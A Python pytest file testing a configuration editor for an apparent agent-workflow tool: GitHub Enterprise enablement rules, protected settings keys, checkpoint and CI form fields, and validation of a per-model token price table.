_GHE_ON = ["github_enterprise", "enabled"]
_GHE_CONNS = ["github_enterprise", "connections"]
_GHE_REFUSAL = "Connect a host first: press Connect in Your settings → Integrations"


def _ghe_log(event: str, org: str = "acme", host: str = "ghe.acme.example", **fields) -> None:
    from agentflow import integrations_view

    integrations_view.append_log(event, org, host=host, **fields)


def test_ghe_on_refused_without_a_passing_test():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    before = _user_text(path)
    with pytest.raises(Refused) as caught:
        _user_propose((_GHE_ON, True), path=path)
    assert str(caught.value) == _GHE_REFUSAL
    with pytest.raises(Refused):
        _user_save((_GHE_ON, True), path=path)
    assert _user_text(path) == before
    _user_propose((_GHE_ON, False), path=path)  # turning it off is allowed


def test_ghe_on_refused_with_no_connection_at_all():
    path = _user_file({"github": {"enabled": True}})
    with pytest.raises(Refused) as caught:
        _user_propose((_GHE_ON, True), path=path)
    assert str(caught.value) == _GHE_REFUSAL


def test_ghe_on_allowed_after_a_stored_token():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    _ghe_log("ghe_token_replaced")
    proposal = _user_propose((_GHE_ON, True), path=path)
    assert yaml.safe_load(proposal.text)["github_enterprise"]["enabled"] is True
    assert "enabled: true" in proposal.text


def test_ghe_on_allowed_after_a_passing_test_but_not_a_failed_one():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    _ghe_log("ghe_connection_tested", ok=False)
    with pytest.raises(Refused):
        _user_propose((_GHE_ON, True), path=path)
    _ghe_log("ghe_connection_tested", ok=True)
    _user_propose((_GHE_ON, True), path=path)


def test_ghe_on_refused_when_the_same_save_removes_the_passed_connection():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    _ghe_log("ghe_token_replaced")
    other = {"hostname": "ghe.other.example", "organization": "other", "token": "keychain"}
    with pytest.raises(Refused) as caught:
        _user_propose((_GHE_ON, True), (_GHE_CONNS, [other]), path=path)
    assert str(caught.value) == _GHE_REFUSAL
    _user_propose((_GHE_ON, True), (_GHE_CONNS, [_GHE_ENTRY, other]), path=path)  # the passed pair stays listed


def test_ghe_on_allowed_when_the_same_save_adds_nothing_but_keeps_the_passed_connection():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    _ghe_log("ghe_token_replaced")
    proposal = _user_propose((_GHE_ON, True), (_GHE_CONNS, [{**_GHE_ENTRY, "git_auth": "token"}]), path=path)
    assert yaml.safe_load(proposal.text)["github_enterprise"]["enabled"] is True


def test_ghe_on_refused_after_removal():
    path = _user_file({"github": {"enabled": True}, "github_enterprise": {"connections": [_GHE_ENTRY]}})
    _ghe_log("ghe_token_replaced")
    _ghe_log("ghe_token_removed")
    with pytest.raises(Refused) as caught:
        _user_propose((_GHE_ON, True), path=path)
    assert str(caught.value) == _GHE_REFUSAL


def test_ghe_counts_for_both_off():
    from agentflow import integrations

    path = _user_file({"github": {"enabled": False}, "azure_devops": {"enabled": False},
                       "github_enterprise": {"enabled": True}})
    with pytest.raises(Refused) as caught:
        _user_propose((["github_enterprise", "enabled"], False), path=path)
    assert str(caught.value) == integrations.BOTH_OFF
    _user_propose((["azure_devops", "enabled"], False), path=path)  # GHE keeps one host on


def test_pack_form_refuses_host_keys(shipped):
    _, sha = config_edit.read(shipped)
    for key, value in (("forge", "host: azure_repos"), ("tracker", "kind: azure_boards"),
                       ("azure_boards", "project: Web")):
        assert key in config_edit._PROTECTED_KEYS or f"{key}.{value.split(':')[0]}" in config_edit._PROTECTED_KEYS
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED + f"{key}: {{{value}}}\n", repo=REPO)


def test_github_token_is_protected(shipped):
    assert {"github.token", "gitlab.enabled", "gitlab.connections", "gitlab_enterprise.enabled",
            "gitlab_enterprise.connections"} <= set(config_edit._PROTECTED_KEYS)
    assert ("github", "token") not in config_edit.USER_FIELD_KEYS
    with pytest.raises(Refused):
        form(shipped, (["github", "token"], "gh"))


def test_a_hand_written_github_token_survives_a_your_settings_save():
    from agentflow import layers

    path = layers.user_config_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("github:\n  token: gh\n", encoding="utf-8")
    _user_save((["workspace", "digest"], True))
    text = path.read_text(encoding="utf-8")
    assert "token: gh" in text
    assert yaml.safe_load(text) == {"github": {"token": "gh"}, "workspace": {"digest": True}}


def test_the_form_sets_ci_sync_rounds(shipped):
    field = _fields(shipped)[("ci", "sync_rounds")]
    assert (field["kind"], field["min"], field["label"], field["value"]) == ("int", 0, "Sync rounds", 2)
    keys = [f["key"] for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]]
    assert keys[keys.index(["ci", "fix_rounds"]) + 1] == ["ci", "sync_rounds"]
    proposal = form(shipped, (["ci", "sync_rounds"], 3))
    assert not proposal.errors
    lines = changed_lines(proposal.diff)
    assert len(lines) == 2 and lines[0].startswith("-  sync_rounds: 2") and lines[1].startswith("+  sync_rounds: 3")
    assert "# `finish`: resolver sessions" in lines[1]
    config_edit.save(shipped, proposal)
    assert load_config(shipped).ci["sync_rounds"] == 3
    for bad in (-1, 1.5):
        with pytest.raises(EditError, match="Sync rounds must be a whole number"):
            form(shipped, (["ci", "sync_rounds"], bad))


def test_lanes_is_protected(shipped):
    assert "lanes" in config_edit._PROTECTED_KEYS
    assert any(key[0] == "lanes" for key in _rows(config_edit.form_fields(shipped)))
    assert ("lanes",) not in _fields(shipped)
    _, sha = config_edit.read(shipped)
    text = SHIPPED.replace("lanes: [feature, bug, eval, design]", "lanes: [feature, bug]", 1)
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(shipped, sha, text=text, repo=REPO)


def test_the_form_sets_checkpoints(shipped):
    field = _fields(shipped)[("checkpoints",)]
    section = next(s["title"] for s in config_edit.form_fields(shipped)["sections"] if field in s["fields"])
    assert section == "Autonomy"
    assert (field["kind"], field["value_kind"], field["options"]) == ("map", "enum", ["human", "runner"])
    assert field["value"]["idea_answers"] == "human"
    proposal = form(shipped, (["checkpoints"], {**field["value"], "idea_answers": "runner"}))
    assert not proposal.errors
    lines = changed_lines(proposal.diff)
    assert len(lines) == 2 and "idea_answers" in lines[0] and "human" in lines[0]
    assert "idea_answers" in lines[1] and "runner" in lines[1] and "# always: product questions" in lines[1]
    config_edit.save(shipped, proposal)
    assert load_config(shipped).checkpoints["idea_answers"] == "runner"
    added = form(shipped, (["checkpoints"], {"idea_answers": "runner", "my_gate": "human"}))
    assert not added.errors
    assert [line for line in changed_lines(added.diff) if "my_gate" in line] == ["+  my_gate: human"]
    with pytest.raises(EditError, match="each value of Who answers each inner checkpoint must be one of human, runner"):
        form(shipped, (["checkpoints"], {"idea_answers": "ask"}))


def test_an_approved_checkpoint_name_is_a_validate_error(shipped):
    value = _fields(shipped)[("checkpoints",)]["value"]
    proposal = form(shipped, (["checkpoints"], {**value, "plan_approved": "human"}))
    assert [i.path for i in proposal.errors] == ["checkpoints.plan_approved"]


def test_checkpoints_on_a_sparse_pack(sparse_repo):
    path = _sparse(sparse_repo)
    assert "checkpoints" not in path.read_text(encoding="utf-8")
    proposal = _sparse_form(path, (["checkpoints"], {"idea_answers": "runner"}))
    assert not proposal.errors
    assert [line for line in changed_lines(proposal.diff)] == ["+checkpoints: {idea_answers: runner}"]


def test_other_maps_check_as_before(shipped):
    with pytest.raises(EditError):
        form(shipped, (["autonomy", "resolve_kinds"], {"blocked": 0}))
    assert not form(shipped, (["agents", "claude", "models"], {"plan": "anything"})).errors


# --------------------------------------------------------------------------- agents.claude.prices: the `table` kind

PRICES = ("agents", "claude", "prices")
PRICES_LABEL = "Prices (USD per 1M tokens)"
ROW = dict.fromkeys(config.PRICE_KEYS, 1.0)


def test_the_prices_table_lists_the_effective_rows(shipped):
    data = config_edit.form_fields(shipped)
    section = next(s for s in data["sections"] if s["title"] == "Agent: claude")
    keys = [tuple(f["key"]) for f in section["fields"]]
    assert PRICES in keys and keys.index(("agents", "claude", "read_only_roles")) < keys.index(PRICES)
    field = _fields(shipped)[PRICES]
    assert field["kind"] == "table" and field["columns"] == list(config.PRICE_KEYS)
    assert field["value"] == yaml.safe_load(SHIPPED)["agents"]["claude"]["prices"]
    assert field["help"].startswith("USD per 1M tokens")      # every row is the pack's own: no inherited-row note
    assert config_edit._INHERITED_ENTRY not in field["help"]
    assert _fields(shipped)[("agents", "codex", "prices")]["kind"] == "table"  # every agent prices its sessions


def test_a_new_price_row_is_written_whole(shipped):
    rows = _fields(shipped)[PRICES]["value"]
    proposal = form(shipped, (list(PRICES), {**rows, "claude-test-6[1m]": {**ROW, "input": 3}}))
    assert not proposal.errors
    added = [line for line in changed_lines(proposal.diff) if line.startswith("+")]
    assert len(added) == 1 and "claude-test-6[1m]" in added[0]
    assert all(name in added[0] for name in config.PRICE_KEYS)
    config_edit.save(shipped, proposal)
    saved = load_config(shipped).agents["claude"].prices["claude-test-6[1m]"]
    assert saved["input"] == 3 and saved["output"] == 1.0
    comments = [line for line in SHIPPED.splitlines() if line.lstrip().startswith("#")]
    assert all(line in shipped.read_text(encoding="utf-8") for line in comments)


def test_editing_one_cell_of_a_row_changes_one_line(shipped):
    rows = _fields(shipped)[PRICES]["value"]
    edited = {**rows, "claude-haiku-5-5": {**rows["claude-haiku-5-5"], "output": 0.6}}
    proposal = form(shipped, (list(PRICES), edited))
    assert not proposal.errors
    lines = changed_lines(proposal.diff)
    assert len(lines) == 2 and lines[0].startswith("-") and lines[1].startswith("+")
    assert "claude-haiku-5-5" in lines[0] and "claude-haiku-5-5" in lines[1] and "0.6" in lines[1]


def test_an_inherited_price_row_edited_becomes_the_packs(sparse_repo):
    path = _sparse(sparse_repo)
    assert "prices" not in path.read_text(encoding="utf-8")
    field = _fields(path)[PRICES]
    assert "null" in field["help"] and "YAML" in field["help"]
    assert config_edit._INHERITED_ENTRY in field["help"]
    rows = field["value"]
    edited = {**rows, "claude-sonnet-5-5": {**rows["claude-sonnet-5-5"], "input": 2.5}}
    proposal = _sparse_form(path, (list(PRICES), edited))
    assert not proposal.errors
    lines = changed_lines(proposal.diff)
    assert any("claude-sonnet-5-5" in line for line in lines)
    assert not any(model in line for line in lines for model in rows if model != "claude-sonnet-5-5")
    assert all(name in " ".join(lines) for name in config.PRICE_KEYS)


def test_a_price_row_back_to_its_default_writes_nothing(sparse_repo):
    path = _sparse(sparse_repo)
    proposal = _sparse_form(path, (list(PRICES), _fields(path)[PRICES]["value"]))
    assert changed_lines(proposal.diff) == []


def test_removing_a_pack_price_row_deletes_it(shipped):
    mine = "      claude-test-6: {input: 1, output: 1, cache_read: 1, cache_write_5m: 1, cache_write_1h: 1}\n"
    anchor = "      claude-haiku-5-5:"
    shipped.write_text(SHIPPED.replace(anchor, mine + anchor, 1), encoding="utf-8")
    rows = _fields(shipped)[PRICES]["value"]
    assert "claude-test-6" in rows
    proposal = form(shipped, (list(PRICES), {k: v for k, v in rows.items() if k != "claude-test-6"}))
    assert not proposal.errors
    lines = changed_lines(proposal.diff)
    assert len(lines) == 1 and lines[0].startswith("-") and "claude-test-6" in lines[0]


def _short(row):
    return {k: v for k, v in row.items() if k != "cache_write_1h"}


@pytest.mark.parametrize("row", [
    _short(ROW), {**ROW, "batch": 1}, {**ROW, "input": -1}, {**ROW, "input": float("inf")},
    {**ROW, "input": True}, {**ROW, "input": "1"}, 5,
])
def test_bad_price_rows_are_refused(shipped, row):
    with pytest.raises(EditError, match=f"^{re.escape(PRICES_LABEL)}.*\\bm\\b"):
        form(shipped, (list(PRICES), {"m": row}))


def test_a_negative_price_names_its_cell(shipped):
    with pytest.raises(EditError) as err:
        form(shipped, (list(PRICES), {"m": {**ROW, "input": -1}}))
    assert str(err.value) == f"{PRICES_LABEL}: m input must be a number (>= 0)"


@pytest.mark.parametrize("value", [{" ": ROW}, []])
def test_a_bad_prices_value_is_refused(shipped, value):
    with pytest.raises(EditError, match=f"^{re.escape(PRICES_LABEL)}"):
        form(shipped, (list(PRICES), value))


def test_the_four_b2_keys_have_a_field_or_protection(shipped):
    form_keys = {
        tuple(f["key"]) for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]
    }
    for key in [("agents", "claude", "prices"), ("ci", "sync_rounds"), ("checkpoints",)]:
        assert any(key[:n] in form_keys for n in range(1, len(key) + 1)), key
    raw = yaml.safe_load(SHIPPED)
    changed = json.loads(json.dumps(raw))
    changed["lanes"] = ["feature"]
    assert "lanes" in config_edit._protected_changes(raw, changed)
